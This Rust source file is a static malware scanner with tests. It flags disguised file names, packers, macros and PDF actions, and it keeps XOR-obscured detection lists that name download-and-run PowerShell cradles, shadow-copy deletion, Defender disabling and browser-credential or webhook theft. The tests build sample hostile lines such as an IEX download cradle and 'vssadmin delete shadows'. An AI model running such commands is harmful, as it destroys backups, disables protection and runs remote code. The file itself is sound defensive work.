//! Virus Total › what a file shows by itself, without running it and without the internet: what it really is, what its name
//! hides, and the words that only a miner, a downloader or a locker has a reason to hold. A sign is a reason to look, not a
//! proof: each one says what was seen, and `Weight::Bad` is kept for what has no honest explanation.

use serde::Serialize;
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Weight {
    /// Worth knowing, says nothing bad.
    Note,
    /// Honest programs do it too, but it needs a look.
    Odd,
    Bad,
}
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Sign {
    pub weight: Weight,
    pub text: String,
}
pub fn sign(weight: Weight, text: impl Into<String>) -> Sign {
    Sign { weight, text: text.into() }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind { Program, Script, Shortcut, Office, Pdf, Archive, Installer, Other }
impl Kind {
    /// It can do something when it is opened.
    pub fn acts(self) -> bool {
        !matches!(self, Kind::Other | Kind::Pdf)
    }
}

/// The words below are searched for, and a virus scanner that reads NEXUS would find them in it and think the worst. So they lie
/// in the program turned around by one number, as the lists of every scanner do; here they can be read.
const TURN: u8 = 0x5A;
const fn hide<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let (mut out, mut i) = ([0u8; N], 0);
    while i < N {
        out[i] = s[i] ^ TURN;
        i += 1;
    }
    out
}
macro_rules! words {
    ($($s:literal),* $(,)?) => { &[$({ const H: &[u8] = &hide($s); H }),*] };
}
pub fn open_word(h: &[u8]) -> Vec<u8> {
    h.iter().map(|b| b ^ TURN).collect()
}

/// The file every scanner agrees to call a virus, made for trying them out. It does nothing.
const TRIAL: &[&[u8]] = words![b"x5o!p%@ap[4\\pzx54(p^)7cc)7}$eicar-standard-antivirus-test-file!$h+h*"];
#[cfg(all(test, windows))]
pub fn trial() -> Vec<u8> {
    open_word(TRIAL[0]).to_ascii_uppercase()
}
/// How a miner talks to those it works for. Nothing else speaks it.
const POOL: &[&[u8]] = words![b"stratum+tcp://", b"stratum+ssl://", b"stratum2+tcp://", b"daemon+http://"];
const MINER: &[&[u8]] = words![b"xmrig", b"cryptonight", b"randomx", b"donate-level", b"minexmr", b"supportxmr", b"nanopool.org", b"2miners.com", b"ethermine.org", b"nicehash", b"moneroocean", b"hashvault", b"--coin=monero", b"kawpow", b"ethash", b"lolminer", b"nbminer", b"phoenixminer"];
/// (what, what it means). In small letters.
const LOCKER: &[&[u8]] = words![b"delete shadows", b"shadowcopy delete", b"recoveryenabled no", b"delete catalog -quiet"];
const SHIELD: &[&[u8]] = words![b"-disablerealtimemonitoring", b"add-mppreference -exclusion", b"disableantispyware", b"-disablebehaviormonitoring"];
const FETCH: &[&[u8]] = words![b"downloadstring(", b"downloadfile(", b"downloaddata(", b"invoke-webrequest", b"start-bitstransfer", b"-urlcache", b"bitsadmin", b"msxml2.xmlhttp", b"winhttp.winhttprequest", b"adodb.stream"];
const SECRET: &[&[u8]] = words![b"-encodedcommand", b" -enc ", b" -e jab", b"frombase64string(", b"-windowstyle hidden", b"-w hidden", b"-w 1 "];
const RUN: &[&[u8]] = words![b"invoke-expression", b"iex(", b"iex ", b"| iex", b"start-process", b"wscript.shell", b"shell.application", b".invoke("];
const THIEF: &[&[u8]] = words![b"\\login data", b"\\local state", b"discord.com/api/webhooks", b"api.telegram.org/bot", b"\\leveldb"];

const PROGRAMS: &[&str] = &["exe", "scr", "com", "pif", "cpl"];
const SCRIPTS: &[&str] = &["bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sh", "reg", "py", "jar"];
/// What a person opens without a thought.
const HARMLESS: &[&str] = &["jpg", "jpeg", "png", "gif", "webp", "bmp", "pdf", "txt", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "mp3", "mp4", "mkv", "avi", "mov", "wav", "zip", "rar", "csv", "rtf", "html"];
/// Files that run or hold something that runs: the ones worth asking about.
pub fn runs_by_name(name: &str) -> bool {
    let e = ext(name);
    PROGRAMS.contains(&e.as_str()) || SCRIPTS.contains(&e.as_str()) && e != "py" || ["msi", "msix", "appx", "lnk", "dll", "sys", "iso", "img"].contains(&e.as_str())
}
pub fn ext(name: &str) -> String {
    name.rsplit_once('.').map(|(_, e)| e.trim().to_ascii_lowercase()).unwrap_or_default()
}

fn holds(hay: &[u8], list: &[&[u8]]) -> usize {
    list.iter().filter(|w| find(hay, &open_word(w))).count()
}
/// `hay` is in small letters already.
pub fn find(hay: &[u8], needle: &[u8]) -> bool {
    let Some(&first) = needle.first() else { return false };
    let mut from = 0;
    while let Some(at) = hay[from..].iter().position(|b| *b == first) {
        let i = from + at;
        if hay.len() - i < needle.len() {
            return false;
        }
        if &hay[i..i + needle.len()] == needle {
            return true;
        }
        from = i + 1;
    }
    false
}

pub struct Look {
    pub kind: Kind,
    pub label: &'static str,
    pub signs: Vec<Sign>,
}

/// What the name alone gives away.
pub fn by_name(name: &str) -> Vec<Sign> {
    let mut out = vec![];
    if name.chars().any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')) {
        out.push(sign(Weight::Bad, "Its name holds a hidden sign that turns letters around, so it looks like another kind of file"));
    }
    let parts: Vec<&str> = name.rsplitn(3, '.').collect();
    if let [last, before, _] = parts[..] {
        let (last, before) = (last.trim().to_ascii_lowercase(), before.trim().to_ascii_lowercase());
        if (PROGRAMS.contains(&last.as_str()) || SCRIPTS.contains(&last.as_str()) || last == "lnk") && HARMLESS.contains(&before.as_str()) {
            out.push(sign(Weight::Bad, format!("It pretends to be a .{before}, but it is a .{last} that runs when it is opened")));
        }
    }
    if name.contains("          ") {
        out.push(sign(Weight::Odd, "Its name has a long gap that pushes the real ending out of sight"));
    }
    out
}

/// At most this much of a file is searched for words, from its beginning and from its end, where such things lie. Less of each when
/// there are hundreds of them.
const PART: u64 = 24 * 1024 * 1024;
const PART_OF_MANY: u64 = 6 * 1024 * 1024;
fn parts(f: &mut File, size: u64, part: u64) -> std::io::Result<Vec<u8>> {
    let mut all = Vec::new();
    f.by_ref().take(part).read_to_end(&mut all)?;
    if size > part {
        f.seek(SeekFrom::Start((size - part).max(part)))?;
        f.take(part).read_to_end(&mut all)?;
    }
    Ok(all)
}
/// Small letters, and UTF-16 written as plain text beside it: Windows writes its words with a zero after every letter.
fn readable(raw: &[u8]) -> Vec<u8> {
    let mut low = raw.to_ascii_lowercase();
    let mut wide = Vec::new();
    let mut i = 0;
    while i + 1 < low.len() {
        if low[i + 1] == 0 && (0x20..0x7F).contains(&low[i]) {
            wide.push(low[i]);
            i += 2;
        } else {
            if wide.last().is_some_and(|b| *b != b'\n') {
                wide.push(b'\n');
            }
            i += 1;
        }
    }
    low.push(b'\n');
    low.extend(wide);
    low
}

pub fn look(path: &Path, name: &str, many: bool) -> std::io::Result<Look> {
    let mut f = File::open(path)?;
    let size = f.metadata()?.len();
    let raw = parts(&mut f, size, if many { PART_OF_MANY } else { PART })?;
    let mut signs = by_name(name);
    let e = ext(name);
    let (kind, label) = kind_of(&raw, &e);
    let low = readable(&raw);
    if raw.len() < 200 && find(&low, &open_word(TRIAL[0])) {
        signs.push(sign(Weight::Bad, "It is the EICAR test file: harmless, made to see whether scanners are awake"));
    }
    if kind == Kind::Program {
        if HARMLESS.contains(&e.as_str()) {
            signs.push(sign(Weight::Bad, format!("It is called .{e}, but inside it is a program")));
        }
        program(&raw, &mut signs);
    }
    if kind.acts() {
        let (pool, miner) = (holds(&low, POOL), holds(&low, MINER));
        if pool > 0 && miner > 0 || miner > 2 {
            signs.push(sign(Weight::Odd, "It holds the words of a program that mines coins. If you did not install a miner, this is one"));
        } else if pool > 0 {
            signs.push(sign(Weight::Odd, "It can talk to a pool where coins are mined"));
        }
    }
    if matches!(kind, Kind::Script | Kind::Shortcut) {
        script(&low, kind, &mut signs);
    }
    match kind {
        Kind::Office => office(path, &raw, &e, &mut signs),
        Kind::Archive => archive(path, &mut signs),
        Kind::Pdf => {
            let acts = find(&low, b"/openaction") || find(&low, b"/aa");
            if find(&low, b"/launch") {
                signs.push(sign(Weight::Odd, "This PDF can ask to start a program"));
            } else if acts && find(&low, b"/javascript") {
                signs.push(sign(Weight::Odd, "This PDF runs a script when it is opened"));
            }
            if find(&low, b"/embeddedfile") {
                signs.push(sign(Weight::Note, "There are files attached inside it"));
            }
        }
        _ => {}
    }
    signs.sort_by(|a, b| b.weight.cmp(&a.weight));
    Ok(Look { kind, label, signs })
}

fn kind_of(raw: &[u8], e: &str) -> (Kind, &'static str) {
    match raw {
        [b'M', b'Z', ..] if raw.len() > 0x40 => (Kind::Program, if e == "dll" { "Program library" } else if e == "sys" { "Driver" } else { "Windows program" }),
        [0x7F, b'E', b'L', b'F', ..] => (Kind::Program, "Linux program"),
        [0xCF, 0xFA, 0xED, 0xFE, ..] | [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 1..=8, ..] => (Kind::Program, "Mac program"),
        [0x4C, 0, 0, 0, 1, 0x14, 2, 0, ..] => (Kind::Shortcut, "Shortcut"),
        [0xD0, 0xCF, 0x11, 0xE0, ..] => if e == "msi" { (Kind::Installer, "Installer") } else { (Kind::Office, "Office document") },
        [b'%', b'P', b'D', b'F', ..] => (Kind::Pdf, "PDF"),
        [b'P', b'K', 3, 4, ..] => match e {
            "docx" | "docm" | "dotm" | "xlsx" | "xlsm" | "xltm" | "pptx" | "pptm" | "ppsm" | "odt" | "ods" => (Kind::Office, "Office document"),
            "jar" => (Kind::Archive, "Java program"),
            "apk" => (Kind::Archive, "Android app"),
            _ => (Kind::Archive, "ZIP archive"),
        },
        [b'7', b'z', 0xBC, 0xAF, ..] => (Kind::Archive, "7z archive"),
        [b'R', b'a', b'r', b'!', ..] => (Kind::Archive, "RAR archive"),
        [b'#', b'!', ..] => (Kind::Script, "Script"),
        _ if SCRIPTS.contains(&e) => (Kind::Script, "Script"),
        _ if matches!(e, "iso" | "img") => (Kind::Archive, "Disc image"),
        _ => (Kind::Other, ""),
    }
}

/// The table at the front of a Windows program.
fn program(raw: &[u8], signs: &mut Vec<Sign>) {
    let at = |i: usize| raw.get(i..i + 4).map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]) as usize);
    let Some(pe) = at(0x3C).filter(|p| raw.get(*p..p + 4) == Some(b"PE\0\0")) else { return };
    let half = |i: usize| raw.get(i..i + 2).map(|b| u16::from_le_bytes([b[0], b[1]]) as usize).unwrap_or(0);
    let (n, extra) = (half(pe + 6), half(pe + 20));
    let names: Vec<String> = (0..n.min(96)).filter_map(|i| raw.get(pe + 24 + extra + i * 40..pe + 24 + extra + i * 40 + 8)).map(|b| String::from_utf8_lossy(b).trim_end_matches('\0').to_ascii_lowercase()).collect();
    // Packed honestly, or wrapped so that nobody can look inside. Both are used by good programs too, above all games.
    if names.iter().any(|s| s.starts_with("upx")) {
        signs.push(sign(Weight::Note, "It is packed with UPX, which makes it smaller and harder to look into"));
    }
    if names.iter().any(|s| [".themida", ".winlice", ".vmp0", ".vmp1", ".enigma1", ".aspack", ".mpress1", ".petite"].contains(&s.as_str())) {
        signs.push(sign(Weight::Odd, "It is wrapped so that nobody can look inside. Games do that against cheaters, viruses against scanners"));
    }
}

fn script(low: &[u8], kind: Kind, signs: &mut Vec<Sign>) {
    if holds(low, LOCKER) > 0 {
        signs.push(sign(Weight::Bad, "It deletes the copies Windows keeps for bad days, as programs that lock your files for money do first"));
    }
    if holds(low, SHIELD) > 0 {
        signs.push(sign(Weight::Bad, "It switches off parts of Windows Defender"));
    }
    let (fetch, secret, run) = (holds(low, FETCH) > 0 || find(low, b"mshta http"), holds(low, SECRET) > 0, holds(low, RUN) > 0);
    if fetch && (run || secret) || secret && run {
        signs.push(sign(if kind == Kind::Shortcut || fetch && secret { Weight::Bad } else { Weight::Odd }, "It takes something from the internet and runs it, or hides what it runs"));
    } else if secret {
        signs.push(sign(Weight::Odd, "It hides what it runs"));
    }
    if holds(low, THIEF) > 0 {
        signs.push(sign(Weight::Odd, "It reads where browsers keep passwords, or sends things to a chat"));
    }
}

fn office(path: &Path, raw: &[u8], e: &str, signs: &mut Vec<Sign>) {
    let macros = if raw.starts_with(b"PK") {
        names_in(path).iter().any(|(n, _)| n.to_ascii_lowercase().ends_with("vbaproject.bin"))
    } else {
        let wide: Vec<u8> = "_VBA_PROJECT".encode_utf16().flat_map(u16::to_le_bytes).collect();
        raw.windows(wide.len()).any(|w| w == wide)
    };
    if macros && matches!(e, "docx" | "xlsx" | "pptx") {
        signs.push(sign(Weight::Bad, format!("It holds macros, which a .{e} never does")));
    } else if macros {
        signs.push(sign(Weight::Odd, "It holds macros: small programs. Do not allow them unless you know who wrote them"));
    }
}

/// What a ZIP holds: names, and whether they are locked.
fn names_in(path: &Path) -> Vec<(String, bool)> {
    let Some(mut z) = File::open(path).ok().and_then(|f| zip::ZipArchive::new(f).ok()) else { return vec![] };
    (0..z.len().min(5000)).filter_map(|i| z.by_index_raw(i).ok().and_then(|f| Some((f.name().ok()?.into_owned(), f.encrypted())))).collect()
}
fn archive(path: &Path, signs: &mut Vec<Sign>) {
    let all = names_in(path);
    let short = |n: &str| n.rsplit(['/', '\\']).next().unwrap_or(n).to_string();
    for (n, _) in &all {
        if let Some(s) = by_name(&short(n)).into_iter().find(|s| s.weight == Weight::Bad) {
            signs.push(sign(Weight::Bad, format!("Inside, {}: {}", short(n), s.text)));
            break;
        }
    }
    if all.iter().any(|(n, locked)| *locked && runs_by_name(n)) {
        signs.push(sign(Weight::Odd, "There is a program in it, locked with a password: no scanner can look at it. Who sends viruses does that"));
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn seen(name: &str, bytes: &[u8]) -> Look {
        let d = tempfile::tempdir().unwrap();
        let p = d.path().join("x");
        std::fs::write(&p, bytes).unwrap();
        look(&p, name, false).unwrap()
    }
    fn worst(l: &Look) -> Option<Weight> {
        l.signs.iter().map(|s| s.weight).max()
    }
    fn exe(section: &[u8], more: &[u8]) -> Vec<u8> {
        let mut b = vec![0u8; 0x200];
        b[..2].copy_from_slice(b"MZ");
        b[0x3C] = 0x80;
        b[0x80..0x84].copy_from_slice(b"PE\0\0");
        b[0x86] = 1;
        b[0x98..0x98 + section.len()].copy_from_slice(section);
        b.extend_from_slice(more);
        b
    }

    #[test]
    fn what_hides_behind_a_name() {
        assert_eq!(by_name("invoice.pdf.exe")[0].weight, Weight::Bad);
        assert_eq!(by_name("photo\u{202E}gpj.exe")[0].weight, Weight::Bad);
        for good in ["setup.exe", "NEXUS 1.0.0.82 Setup.exe", "archive.tar.gz", "jquery.min.js", "my.holiday.photo.jpg", "a.b.exe", "report.docx"] {
            assert!(by_name(good).is_empty(), "{good}");
        }
    }

    #[test]
    fn bad_things_are_named_and_good_ones_left_in_peace() {
        // Put together here, so that no scanner takes the test for the thing.
        let trial = String::from_utf8(open_word(TRIAL[0])).unwrap().to_ascii_uppercase();
        assert_eq!(worst(&seen("a.txt", trial.as_bytes())), Some(Weight::Bad));
        assert_eq!(worst(&seen("holiday.jpg", &exe(b".text", b""))), Some(Weight::Bad));
        assert_eq!(seen("setup.exe", &exe(b".text", b"hello")).signs, []);
        assert_eq!(worst(&seen("setup.exe", &exe(b"UPX0", b""))), Some(Weight::Note));
        assert_eq!(worst(&seen("game.exe", &exe(b".vmp0", b""))), Some(Weight::Odd));
        let miner: Vec<u8> = [open_word(POOL[0]), b"pool.example:3333 ".to_vec(), open_word(MINER[0])].concat();
        assert!(seen("helper.exe", &exe(b".text", &miner)).signs[0].text.contains("mines coins"));
        let wide: Vec<u8> = String::from_utf8(miner.clone()).unwrap().encode_utf16().flat_map(u16::to_le_bytes).collect();
        assert!(seen("helper.exe", &exe(b".text", &wide)).signs[0].text.contains("mines coins"), "also in the letters of Windows");
        // A page about mining is not a miner.
        assert_eq!(seen("about.txt", &miner).signs, []);

        let w = |l: &[&[u8]], i: usize| String::from_utf8(open_word(l[i])).unwrap();
        assert_eq!(worst(&seen("a.ps1", format!("IEX (New-Object Net.WebClient).{}'http://x')  {}", w(FETCH, 0), w(SECRET, 0)).as_bytes())), Some(Weight::Bad));
        assert_eq!(worst(&seen("a.bat", format!("vssadmin {} /all /quiet", w(LOCKER, 0)).as_bytes())), Some(Weight::Bad));
        assert_eq!(worst(&seen("a.ps1", format!("Set-MpPreference {} $true", w(SHIELD, 0)).as_bytes())), Some(Weight::Bad));
        for good in ["@echo off\r\ncd /d %~dp0\r\nnode server.js\r\npause", "Get-ChildItem | Sort-Object Length", "#!/bin/bash\ncurl -O https://example.com/a.zip\n"] {
            assert_eq!(seen("run.bat", good.as_bytes()).signs, [], "{good}");
        }
    }

    fn zip_of(files: &[(&str, &[u8])], password: bool) -> Vec<u8> {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (n, b) in files {
            let o = zip::write::SimpleFileOptions::default();
            if password {
                z.start_file(*n, o.with_aes_encryption(zip::AesMode::Aes256, "secret")).unwrap();
            } else {
                z.start_file(*n, o).unwrap();
            }
            z.write_all(b).unwrap();
        }
        z.finish().unwrap().into_inner()
    }
    #[test]
    fn documents_and_archives() {
        let m: &[(&str, &[u8])] = &[("word/document.xml", b"<a/>"), ("word/vbaProject.bin", b"x")];
        assert_eq!(worst(&seen("a.docm", &zip_of(m, false))), Some(Weight::Odd));
        assert_eq!(worst(&seen("a.docx", &zip_of(m, false))), Some(Weight::Bad));
        assert_eq!(seen("a.docx", &zip_of(&m[..1], false)).signs, []);
        assert!(seen("a.zip", &zip_of(&[("docs/bill.pdf.exe", b"MZ")], false)).signs[0].text.contains("bill.pdf.exe"));
        assert_eq!(worst(&seen("a.zip", &zip_of(&[("setup.exe", b"MZ")], true))), Some(Weight::Odd));
        assert_eq!(seen("a.zip", &zip_of(&[("setup.exe", b"MZ")], false)).signs, []);
        assert_eq!(worst(&seen("a.pdf", b"%PDF-1.7 /OpenAction << /S /JavaScript >>")), Some(Weight::Odd));
        assert_eq!(seen("a.pdf", b"%PDF-1.7 hello").signs, []);
    }
}
